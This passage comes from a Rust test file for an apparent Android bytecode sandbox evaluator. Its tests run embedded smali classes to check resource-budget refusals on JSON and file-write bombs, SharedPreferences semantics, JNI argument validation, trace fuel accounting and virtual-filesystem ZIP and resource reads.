    invoke-virtual {v6, v4}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v6, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/4 v2, 0x1
    const/4 v3, 0x0
    invoke-virtual {v0, v2, v3}, Lorg/json/JSONArray;->optBoolean(IZ)Z
    move-result v2
    invoke-virtual {v6, v2}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v6, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/4 v2, 0x5
    const/4 v3, 0x1
    invoke-virtual {v0, v2, v3}, Lorg/json/JSONArray;->optBoolean(IZ)Z
    move-result v0
    invoke-virtual {v6, v0}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static uriEqualsOpaque(Ljava/lang/Object;)Z
    .registers 2
    const-string v0, "https://example.org"
    invoke-static {v0}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;
    move-result-object v0
    invoke-virtual {v0, p0}, Landroid/net/Uri;->equals(Ljava/lang/Object;)Z
    move-result v0
    return v0
.end method

.method public static prefsPutThenClear(Landroid/content/Context;)Ljava/lang/String;
    .registers 6
    const-string v0, "prefs"
    const/4 v1, 0x0
    invoke-virtual {p0, v0, v1}, Landroid/content/Context;->getSharedPreferences(Ljava/lang/String;I)Landroid/content/SharedPreferences;
    move-result-object v0

    # Seed an older key "old" = "stale"
    invoke-interface {v0}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;
    move-result-object v1
    const-string v2, "old"
    const-string v3, "stale"
    invoke-interface {v1, v2, v3}, Landroid/content/SharedPreferences$Editor;->putString(Ljava/lang/String;Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;
    move-result-object v1
    invoke-interface {v1}, Landroid/content/SharedPreferences$Editor;->commit()Z

    # Now putString("k", "v").clear().commit() — AOSP clears existing keys first, retaining "k" = "v"!
    invoke-interface {v0}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;
    move-result-object v1
    const-string v3, "k"
    const-string v4, "v"
    invoke-interface {v1, v3, v4}, Landroid/content/SharedPreferences$Editor;->putString(Ljava/lang/String;Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;
    move-result-object v1
    invoke-interface {v1}, Landroid/content/SharedPreferences$Editor;->clear()Landroid/content/SharedPreferences$Editor;
    move-result-object v1
    invoke-interface {v1}, Landroid/content/SharedPreferences$Editor;->commit()Z

    const-string v1, "gone"
    invoke-interface {v0, v2, v1}, Landroid/content/SharedPreferences;->getString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;
    move-result-object v1
    const-string v2, "missing"
    invoke-interface {v0, v3, v2}, Landroid/content/SharedPreferences;->getString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0

    new-instance v2, Ljava/lang/StringBuilder;
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v1, ":"
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn w12_fix_json_bombs_prefs_clear_and_minor_android_fixes() {
    with_smali(
        &[("W12FixAndroid.smali", W12_FIX_JSON_AND_PREFS_SMALI)],
        |p| {
            let lift = lift_fn(p);

            // 1. Exponential JSON clone bomb fails cleanly with Budget refusal (no OOM).
            let m_clone = find_method(
                p,
                "Ltest/W12FixAndroid;",
                "jsonCloneBomb",
                "()Ljava/lang/String;",
            );
            let mut req_clone = base_req(m_clone, vec![]);
            req_clone.max_fuel = 1_000_000;
            let rep_clone =
                eval_sandbox_report(p, &lift, None, None, SandboxRequest::new(req_clone));
            assert_eq!(
                rep_clone.response.status,
                EvalStatus::Refused,
                "{rep_clone:?}"
            );
            assert!(
                rep_clone
                    .response
                    .refusal
                    .as_deref()
                    .is_some_and(|r| r.contains("budget") || r.contains("JSON node limit")),
                "expected budget refusal for JSON clone bomb, got {:?}",
                rep_clone.response.refusal
            );

            // 2. JSONArray.put(65536, 1) resize bomb fails cleanly with Budget refusal (no OOM).
            let m_resize = find_method(p, "Ltest/W12FixAndroid;", "jsonArrayResizeBomb", "()I");
            let mut req_resize = base_req(m_resize, vec![]);
            req_resize.max_fuel = 1_000_000;
            let rep_resize =
                eval_sandbox_report(p, &lift, None, None, SandboxRequest::new(req_resize));
            assert_eq!(
                rep_resize.response.status,
                EvalStatus::Refused,
                "{rep_resize:?}"
            );
            assert!(
                rep_resize
                    .response
                    .refusal
                    .as_deref()
                    .is_some_and(|r| r.contains("budget") || r.contains("JSON node limit")),
                "expected budget refusal for JSONArray resize bomb, got {:?}",
                rep_resize.response.refusal
            );

            // 3. JSONArray.put(ID), optDouble(ID)D, optBoolean(IZ)Z overloads work.
            let m_overloads = find_method(
                p,
                "Ltest/W12FixAndroid;",
                "jsonArrayExtraOverloads",
                "()Ljava/lang/String;",
            );
            let rep_ov = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(m_overloads, vec![])),
            );
            assert_eq!(rep_ov.response.status, EvalStatus::Returned, "{rep_ov:?}");
            assert_eq!(
                wire_text(rep_ov.response.value.as_ref().unwrap()),
                "35|95|true|true"
            );

            // 4. AndroidObj.equals(opaque) refuses with Opaque instead of returning false.
            let m_eq = find_method(
                p,
                "Ltest/W12FixAndroid;",
                "uriEqualsOpaque",
                "(Ljava/lang/Object;)Z",
            );
            let rep_eq = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(
                    m_eq,
                    vec![WireValue::Unknown {
                        ty: "Ljava/lang/Object;".into(),
                        receiver: false,
                    }],
                )),
            );
            assert_eq!(rep_eq.response.status, EvalStatus::Refused, "{rep_eq:?}");
            assert!(
                rep_eq
                    .response
                    .refusal
                    .as_deref()
                    .is_some_and(|r| r.contains("opaque")),
                "expected opaque refusal, got {:?}",
                rep_eq.response.refusal
            );

            // 5. SharedPreferences.Editor putString("k", "v").clear().commit() clears old keys first
            //    and retains "k" = "v" per AOSP SharedPreferencesImpl.
            let m_prefs = find_method(
                p,
                "Ltest/W12FixAndroid;",
                "prefsPutThenClear",
                "(Landroid/content/Context;)Ljava/lang/String;",
            );
            let rep_prefs = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(
                    m_prefs,
                    vec![WireValue::Unknown {
                        ty: "Landroid/content/Context;".into(),
                        receiver: false,
                    }],
                )),
            );
            assert_eq!(
                rep_prefs.response.status,
                EvalStatus::Returned,
                "{rep_prefs:?}"
            );
            assert_eq!(
                wire_text(rep_prefs.response.value.as_ref().unwrap()),
                "gone:v"
            );
        },
    )
    .expect("smali test ran");
}

const W12_JNI_BASE_SMALI: &str = r".class public Ltest/JniBase;
.super Ljava/lang/Object;

.field public val:I

.method public constructor <init>(I)V
    .registers 2
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    iput p1, p0, Ltest/JniBase;->val:I
    return-void
.end method

.method public static superStatic(I)I
    .registers 2
    add-int/lit8 v0, p0, 0x64
    return v0
.end method
";

const W12_JNI_SUB_SMALI: &str = r".class public Ltest/JniSub;
.super Ltest/JniBase;

.method public constructor <init>(I)V
    .registers 2
    invoke-direct {p0, p1}, Ltest/JniBase;-><init>(I)V
    return-void
.end method
";

const W12_JNI_OTHER_SMALI: &str = r".class public Ltest/JniOther;
.super Ljava/lang/Object;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method
";

const W12_JNI_APP_SMALI: &str = r".class public Ltest/JniApp;
.super Landroid/app/Application;

.method public constructor <init>()V
    .registers 1
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method
";

const W12_JNI_HARNESS_SMALI: &str = r#".class public Ltest/JniHarness;
.super Ljava/lang/Object;

.method public static boom()V
    .registers 2
    new-instance v0, Ljava/lang/IllegalStateException;
    const-string v1, "from-jni-callback"
    invoke-direct {v0, v1}, Ljava/lang/IllegalStateException;-><init>(Ljava/lang/String;)V
    throw v0
.end method

.method public static native probe(Ltest/JniSub;Ltest/JniOther;Ltest/JniApp;)Ljava/lang/String;
.end method

.method public static runAll()Ljava/lang/String;
    .registers 5
    new-instance v0, Ltest/JniSub;
    const/4 v1, 0x7
    invoke-direct {v0, v1}, Ltest/JniSub;-><init>(I)V
    new-instance v1, Ltest/JniOther;
    invoke-direct {v1}, Ltest/JniOther;-><init>()V
    new-instance v2, Ltest/JniApp;
    invoke-direct {v2}, Ltest/JniApp;-><init>()V
    invoke-static {v0, v1, v2}, Ltest/JniHarness;->probe(Ltest/JniSub;Ltest/JniOther;Ltest/JniApp;)Ljava/lang/String;
    move-result-object v0

    # Trigger an unrelated JDK exception via Integer.parseInt("bad"): must throw NumberFormatException,
    # NOT the stale IllegalStateException absorbed inside probe()!
    :try_start
    const-string v1, "bad"
    invoke-static {v1}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I
    :try_end
    .catch Ljava/lang/NumberFormatException; {:try_start .. :try_end} :nfe
    .catch Ljava/lang/IllegalStateException; {:try_start .. :try_end} :stale
    const-string v1, ":no-throw"
    invoke-virtual {v0, v1}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0
    return-object v0

    :nfe
    move-exception v1
    const-string v1, ":nfe-ok"
    invoke-virtual {v0, v1}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0
    return-object v0

    :stale
    move-exception v1
    const-string v1, ":LEAKED-STALE-ISE"
    invoke-virtual {v0, v1}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn w12_fix_jni_vm_view_validation_super_framework_and_pending_exception_isolation() {
    struct ValidationBridge;

    impl JniBridgeHost for ValidationBridge {
        fn load_library(
            &self,
            _name_or_path: &str,
            _is_path: bool,
            _vm: &mut dyn JniVmView,
        ) -> Result<(), Refusal> {
            Ok(())
        }

        fn call_native(
            &self,
            call: &NativeCall,
            vm: &mut dyn JniVmView,
        ) -> Result<Option<WireValue>, Refusal> {
            let sub_ref = &call.args[0];
            let other_ref = &call.args[1];
            let app_ref = &call.args[2];

            // 1. Mismatched arg type in call_method (Long instead of Int) -> rejected!
            assert!(
                vm.call_method(
                    "Ltest/JniBase;",
                    "superStatic",
                    "(I)I",
                    true,
                    &[WireValue::Long(5)]
                )
                .is_err(),
                "call_method must reject Long for I parameter"
            );

            // 2. Mismatched arg type in new_object (String instead of Int) -> rejected!
            assert!(
                vm.new_object("Ltest/JniBase;", "(I)V", &[WireValue::string("bad")])
                    .is_err(),
                "new_object must reject String for I parameter"
            );

            // 3. Mismatched field value type in set_field (Long instead of Int) -> rejected!
            assert!(
                vm.set_field(
                    "Ltest/JniBase;",
                    "val",
                    "I",
                    false,
                    Some(sub_ref),
                    &WireValue::Long(99)
                )
                .is_err(),
                "set_field must reject Long for I field"
            );

            // 4. Wrong receiver class in get_field and set_field -> rejected!
            assert!(
                vm.get_field("Ltest/JniBase;", "val", "I", false, Some(other_ref))
                    .is_err(),
                "get_field must reject unrelated receiver class"
            );
            assert!(
                vm.set_field(
                    "Ltest/JniBase;",
                    "val",
                    "I",
                    false,
                    Some(other_ref),
                    &WireValue::Int(12)
                )
                .is_err(),
                "set_field must reject unrelated receiver class"
            );

            // 5. Valid inherited static method lookup via subclass (allow_super = true):
            let super_val = vm.call_method(
                "Ltest/JniSub;",
                "superStatic",
                "(I)I",
                true,
                &[WireValue::Int(23)],
            )?;
            assert_eq!(super_val, Some(WireValue::Int(123)));

            // 6. Inherited framework method on program subclass (JniApp extends Application):
            let pkg = vm.call_method(
                "Ltest/JniApp;",
                "getPackageName",
                "()Ljava/lang/String;",
                false,
                std::slice::from_ref(app_ref),
            )?;
            let pkg_str = wire_text(pkg.as_ref().expect("package name"));

            // 7. Invoke throwing DEX method and ABSORB the Err: pending_exception must NOT leak!
            let boom_res = vm.call_method("Ltest/JniHarness;", "boom", "()V", true, &[]);
            assert!(boom_res.is_err(), "boom() must return Err");

            Ok(Some(WireValue::string(&format!("ok:{pkg_str}"))))
        }
    }

    with_smali(
        &[
            ("JniBase.smali", W12_JNI_BASE_SMALI),
            ("JniSub.smali", W12_JNI_SUB_SMALI),
            ("JniOther.smali", W12_JNI_OTHER_SMALI),
            ("JniApp.smali", W12_JNI_APP_SMALI),
            ("JniHarness.smali", W12_JNI_HARNESS_SMALI),
        ],
        |p| {
            let lift = lift_fn(p);
            let ctx = RichApkCtx {
                pkg: "com.acme.jni".to_owned(),
                ver_name: "1.0".to_owned(),
                ver_code: 1,
                certs: Vec::new(),
            };
            let m_run = find_method(p, "Ltest/JniHarness;", "runAll", "()Ljava/lang/String;");
            let bridge = ValidationBridge;
            let rep = eval_sandbox_report(
                p,
                &lift,
                None,
                Some(&ctx),
                SandboxRequest::new(base_req(m_run, vec![])).with_jni_bridge(&bridge),
            );
            assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
            assert_eq!(
                wire_text(rep.response.value.as_ref().unwrap()),
                "ok:com.acme.jni:nfe-ok"
            );
        },
    )
    .expect("smali test ran");
}

#[test]
fn w12_fix_trace_charges_fuel_per_recorded_entry() {
    with_smali(&[("TraceFilter.smali", TRACE_FILTER_SMALI)], |p| {
        let lift = lift_fn(p);
        let m_run = find_method(p, "Ltest/TraceFilter;", "jdkLoopThenProgram", "(I)I");

        let mut req_no_trace = base_req(m_run, vec![WireValue::Int(50)]);
        req_no_trace.max_fuel = 100_000;
        req_no_trace.trace_calls = false;
        let rep_no_trace =
            eval_sandbox_report(p, &lift, None, None, SandboxRequest::new(req_no_trace));
        assert_eq!(rep_no_trace.response.status, EvalStatus::Returned);

        let mut req_trace = base_req(m_run, vec![WireValue::Int(50)]);
        req_trace.max_fuel = 100_000;
        req_trace.trace_calls = true;
        let rep_trace = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(req_trace).with_trace(TraceConfig {
                limit: None,
                program_only: false,
                include: Vec::new(),
                exclude: Vec::new(),
            }),
        );
        assert_eq!(rep_trace.response.status, EvalStatus::Returned);
        let recorded = rep_trace.response.trace.len() as u64;
        assert_eq!(recorded, 54);
        assert_eq!(
            rep_trace.response.fuel_used,
            rep_no_trace.response.fuel_used + recorded
        );
    })
    .expect("smali test ran");
}

// =========================================================================
// Wave 13A: VFS, ZipFile, Resources.openRawResource, Dynamic DEX Capture,
// Reflective Framework Invocation, Field.set*, & Malware Env Essentials
// =========================================================================

struct W13ApkCtx {
    pkg: String,
    raw_resources: HashMap<u32, Vec<u8>>,
    apk_entries: HashMap<String, Vec<u8>>,
}

impl EvalApkContext for W13ApkCtx {
    fn package_name(&self) -> Option<&str> {
        Some(&self.pkg)
    }

    fn version_code(&self) -> Option<i64> {
        Some(42)
    }

    fn string_resource(&self, _res_id: u32) -> Option<String> {
        None
    }

    fn read_asset(&self, path: &str) -> Option<Vec<u8>> {
        self.apk_entries.get(&format!("assets/{path}")).cloned()
    }

    fn raw_resource(&self, res_id: u32) -> Option<Vec<u8>> {
        self.raw_resources.get(&res_id).cloned()
    }

    fn read_apk_entry(&self, entry_path: &str) -> Option<Vec<u8>> {
        self.apk_entries.get(entry_path).cloned()
    }

    fn list_apk_entries(&self) -> Vec<String> {
        let mut keys: Vec<String> = self.apk_entries.keys().cloned().collect();
        keys.sort();
        keys
    }
}

fn build_deflate_zip(entry_name: &str, data: &[u8]) -> Vec<u8> {
    let compressed = miniz_oxide::deflate::compress_to_vec(data, 6);
    let name_bytes = entry_name.as_bytes();
    let mut out = Vec::new();
    // Local file header
    out.extend_from_slice(&[0x50, 0x4b, 0x03, 0x04]);
    out.extend_from_slice(&20u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&8u16.to_le_bytes()); // DEFLATE
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u32.to_le_bytes());
    out.extend_from_slice(&(compressed.len() as u32).to_le_bytes());
    out.extend_from_slice(&(data.len() as u32).to_le_bytes());
    out.extend_from_slice(&(name_bytes.len() as u16).to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(name_bytes);
    out.extend_from_slice(&compressed);

    let cd_off = out.len() as u32;
    let mut cd = Vec::new();
    cd.extend_from_slice(&[0x50, 0x4b, 0x01, 0x02]);
    cd.extend_from_slice(&20u16.to_le_bytes());
    cd.extend_from_slice(&20u16.to_le_bytes());
    cd.extend_from_slice(&0u16.to_le_bytes());
    cd.extend_from_slice(&8u16.to_le_bytes());
    cd.extend_from_slice(&0u16.to_le_bytes());
    cd.extend_from_slice(&0u16.to_le_bytes());
    cd.extend_from_slice(&0u32.to_le_bytes());
    cd.extend_from_slice(&(compressed.len() as u32).to_le_bytes());
    cd.extend_from_slice(&(data.len() as u32).to_le_bytes());
    cd.extend_from_slice(&(name_bytes.len() as u16).to_le_bytes());
    cd.extend_from_slice(&0u16.to_le_bytes());
    cd.extend_from_slice(&0u16.to_le_bytes());
    cd.extend_from_slice(&0u16.to_le_bytes());
    cd.extend_from_slice(&0u16.to_le_bytes());
    cd.extend_from_slice(&0u32.to_le_bytes());
    cd.extend_from_slice(&0u32.to_le_bytes()); // local offset 0
    cd.extend_from_slice(name_bytes);
    let cd_size = cd.len() as u32;
    out.extend_from_slice(&cd);

    // EOCD
    out.extend_from_slice(&[0x50, 0x4b, 0x05, 0x06]);
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&1u16.to_le_bytes());
    out.extend_from_slice(&1u16.to_le_bytes());
    out.extend_from_slice(&cd_size.to_le_bytes());
    out.extend_from_slice(&cd_off.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out
}

const W13A_VFS_SMALI: &str = r#".class public Ltest/W13Vfs;
.super Ljava/lang/Object;

.method private static readAll(Ljava/io/InputStream;)Ljava/lang/String;
    .registers 5
    new-instance v0, Ljava/io/ByteArrayOutputStream;
    invoke-direct {v0}, Ljava/io/ByteArrayOutputStream;-><init>()V
    const/16 v1, 0x10
    new-array v1, v1, [B
    :loop
    invoke-virtual {p0, v1}, Ljava/io/InputStream;->read([B)I
    move-result v2
    const/4 v3, -0x1
    if-eq v2, v3, :done
    const/4 v3, 0x0
    invoke-virtual {v0, v1, v3, v2}, Ljava/io/ByteArrayOutputStream;->write([BII)V
    goto :loop
    :done
    invoke-virtual {p0}, Ljava/io/InputStream;->close()V
    const-string v1, "UTF-8"
    invoke-virtual {v0, v1}, Ljava/io/ByteArrayOutputStream;->toString(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static exerciseAll(Landroid/content/Context;[B)Ljava/lang/String;
    .registers 10
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    # 1. FileOutputStream write + append + File.exists/length/listFiles
    invoke-virtual {p0}, Landroid/content/Context;->getFilesDir()Ljava/io/File;
    move-result-object v1
    new-instance v2, Ljava/io/File;
    const-string v3, "note.txt"
    invoke-direct {v2, v1, v3}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    new-instance v3, Ljava/io/FileOutputStream;
    invoke-direct {v3, v2}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;)V
    const-string v4, "hello"
    invoke-virtual {v4}, Ljava/lang/String;->getBytes()[B
    move-result-object v4
    invoke-virtual {v3, v4}, Ljava/io/FileOutputStream;->write([B)V
    invoke-virtual {v3}, Ljava/io/FileOutputStream;->close()V

    new-instance v3, Ljava/io/FileOutputStream;
    const/4 v4, 0x1
    invoke-direct {v3, v2, v4}, Ljava/io/FileOutputStream;-><init>(Ljava/io/File;Z)V
    const-string v4, "-vfs"
    invoke-virtual {v4}, Ljava/lang/String;->getBytes()[B
    move-result-object v4
    invoke-virtual {v3, v4}, Ljava/io/FileOutputStream;->write([B)V
    invoke-virtual {v3}, Ljava/io/FileOutputStream;->close()V

    invoke-virtual {v2}, Ljava/io/File;->exists()Z
    move-result v3
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    const-string v3, "|"
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2}, Ljava/io/File;->length()J
    move-result-wide v4
    invoke-virtual {v0, v4, v5}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/io/File;->listFiles()[Ljava/io/File;
    move-result-object v1
    array-length v4, v1
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 2. Read back via FileInputStream + ByteArrayOutputStream
    new-instance v4, Ljava/io/FileInputStream;
    invoke-direct {v4, v2}, Ljava/io/FileInputStream;-><init>(Ljava/io/File;)V
    invoke-static {v4}, Ltest/W13Vfs;->readAll(Ljava/io/InputStream;)Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 3. Virtual APK File + ZipFile(ctx.getPackageCodePath())
    invoke-virtual {p0}, Landroid/content/Context;->getPackageCodePath()Ljava/lang/String;
    move-result-object v2
    new-instance v4, Ljava/io/File;
    invoke-direct {v4, v2}, Ljava/io/File;-><init>(Ljava/lang/String;)V
    invoke-virtual {v4}, Ljava/io/File;->exists()Z
    move-result v4
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Z)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    new-instance v4, Ljava/util/zip/ZipFile;
    invoke-direct {v4, v2}, Ljava/util/zip/ZipFile;-><init>(Ljava/lang/String;)V
    const-string v2, "assets/secret.txt"
    invoke-virtual {v4, v2}, Ljava/util/zip/ZipFile;->getEntry(Ljava/lang/String;)Ljava/util/zip/ZipEntry;
    move-result-object v2
    invoke-virtual {v4, v2}, Ljava/util/zip/ZipFile;->getInputStream(Ljava/util/zip/ZipEntry;)Ljava/io/InputStream;
    move-result-object v2
    invoke-static {v2}, Ltest/W13Vfs;->readAll(Ljava/io/InputStream;)Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v4}, Ljava/util/zip/ZipFile;->close()V
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 4. In-memory VFS ZIP (DEFLATE) written via FileOutputStream and read via ZipFile
    const-string v2, "/tmp/bundle.zip"
    new-instance v4, Ljava/io/FileOutputStream;
    invoke-direct {v4, v2}, Ljava/io/FileOutputStream;-><init>(Ljava/lang/String;)V
    invoke-virtual {v4, p1}, Ljava/io/FileOutputStream;->write([B)V
    invoke-virtual {v4}, Ljava/io/FileOutputStream;->close()V

    new-instance v4, Ljava/util/zip/ZipFile;
    invoke-direct {v4, v2}, Ljava/util/zip/ZipFile;-><init>(Ljava/lang/String;)V
    const-string v2, "inner.txt"
    invoke-virtual {v4, v2}, Ljava/util/zip/ZipFile;->getEntry(Ljava/lang/String;)Ljava/util/zip/ZipEntry;
    move-result-object v2
    invoke-virtual {v4, v2}, Ljava/util/zip/ZipFile;->getInputStream(Ljava/util/zip/ZipEntry;)Ljava/io/InputStream;
    move-result-object v2
    invoke-static {v2}, Ltest/W13Vfs;->readAll(Ljava/io/InputStream;)Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v4}, Ljava/util/zip/ZipFile;->close()V
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 5. Resources.openRawResource + Class.getResourceAsStream
    invoke-virtual {p0}, Landroid/content/Context;->getResources()Landroid/content/res/Resources;
    move-result-object v2
    const v4, 0x7f020001
    invoke-virtual {v2, v4}, Landroid/content/res/Resources;->openRawResource(I)Ljava/io/InputStream;
    move-result-object v2
    invoke-static {v2}, Ltest/W13Vfs;->readAll(Ljava/io/InputStream;)Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-class v2, Ltest/W13Vfs;
    const-string v4, "/res/raw/config.txt"
    invoke-virtual {v2, v4}, Ljava/lang/Class;->getResourceAsStream(Ljava/lang/String;)Ljava/io/InputStream;
    move-result-object v2
    invoke-static {v2}, Ltest/W13Vfs;->readAll(Ljava/io/InputStream;)Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static vfsBudgetOverflow()V
    .registers 5
    # Write 1 MiB chunk 40 times -> exceeds 32 MiB limits().vfs_bytes cap!
    const/high16 v0, 0x100000
    new-array v0, v0, [B
    new-instance v1, Ljava/io/FileOutputStream;
    const-string v2, "/tmp/huge.bin"
    invoke-direct {v1, v2}, Ljava/io/FileOutputStream;-><init>(Ljava/lang/String;)V
    const/4 v2, 0x0
    const/16 v3, 0x28
    :loop
    if-ge v2, v3, :done
    invoke-virtual {v1, v0}, Ljava/io/FileOutputStream;->write([B)V
    add-int/lit8 v2, v2, 0x1
    goto :loop
    :done
    invoke-virtual {v1}, Ljava/io/FileOutputStream;->close()V
    return-void
.end method
"#;

#[test]
fn w13a_vfs_file_streams_zipfile_and_raw_resource() {
    with_smali(&[("W13Vfs.smali", W13A_VFS_SMALI)], |p| {
        let lift = lift_fn(p);
        let mut raw_resources = HashMap::new();
        raw_resources.insert(0x7f02_0001, b"raw-secret".to_vec());
        let mut apk_entries = HashMap::new();
        apk_entries.insert("assets/secret.txt".to_owned(), b"apk-zip-ok".to_vec());
        apk_entries.insert("res/raw/config.txt".to_owned(), b"cls-res-ok".to_vec());
        let apk_ctx = W13ApkCtx {
            pkg: "com.acme.vfs".to_owned(),
            raw_resources,
            apk_entries,
        };

        let zip_bytes = build_deflate_zip("inner.txt", b"deflate-ok-from-vfs");
        let zip_arg = WireValue::Array(WireArray::Byte(
            zip_bytes.iter().map(|&b| b as i8).collect(),
        ));
        let ctx_arg = WireValue::Unknown {
            ty: "Landroid/content/Context;".into(),
            receiver: false,
        };

        let m_all = find_method(
            p,
            "Ltest/W13Vfs;",
            "exerciseAll",
            "(Landroid/content/Context;[B)Ljava/lang/String;",
        );
        let mut sess =
            SandboxSession::new(p, &lift, None, Some(&apk_ctx), SandboxPolicy::default());
        let mut req = base_req(m_all, vec![ctx_arg, zip_arg]);
        req.max_fuel = 1_000_000;
        let rep = sess.call(&req);
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        assert_eq!(
            wire_text(rep.response.value.as_ref().unwrap()),
            "true|9|1|hello-vfs|true|apk-zip-ok|deflate-ok-from-vfs|raw-secret|cls-res-ok"
        );

        // Verify SandboxSession::vfs_files() and SandboxReport::artifacts expose written VFS files.
        let vfs_files = sess.vfs_files().expect("vfs_files");
        assert_eq!(
            vfs_files
                .get("/data/user/0/com.acme.vfs/files/note.txt")
                .map(|b| &**b),
            Some(b"hello-vfs".as_slice())
        );
        assert!(
            rep.artifacts.iter().any(|a| {
                a.kind == EvalArtifactKind::VfsFile
                    && &*a.path == "/data/user/0/com.acme.vfs/files/note.txt"
                    && a.bytes == b"hello-vfs"
            }),
            "expected VfsFile artifact, got {:?}",
            rep.artifacts
        );

        // Verify VFS byte-budget cap refuses cleanly with Reason::Budget (no OOM).
        let m_boom = find_method(p, "Ltest/W13Vfs;", "vfsBudgetOverflow", "()V");
        let mut req_boom = base_req(m_boom, vec![]);
        req_boom.max_fuel = 10_000_000;
        let rep_boom = eval_sandbox_report(
            p,
            &lift,
            None,
            Some(&apk_ctx),
            SandboxRequest::new(req_boom),
        );
        assert_eq!(
            rep_boom.response.status,
            EvalStatus::Refused,
            "{rep_boom:?}"
        );
        assert!(
            rep_boom
                .response
                .refusal
                .as_deref()
                .is_some_and(|r| r.contains("budget") || r.contains("limit")),
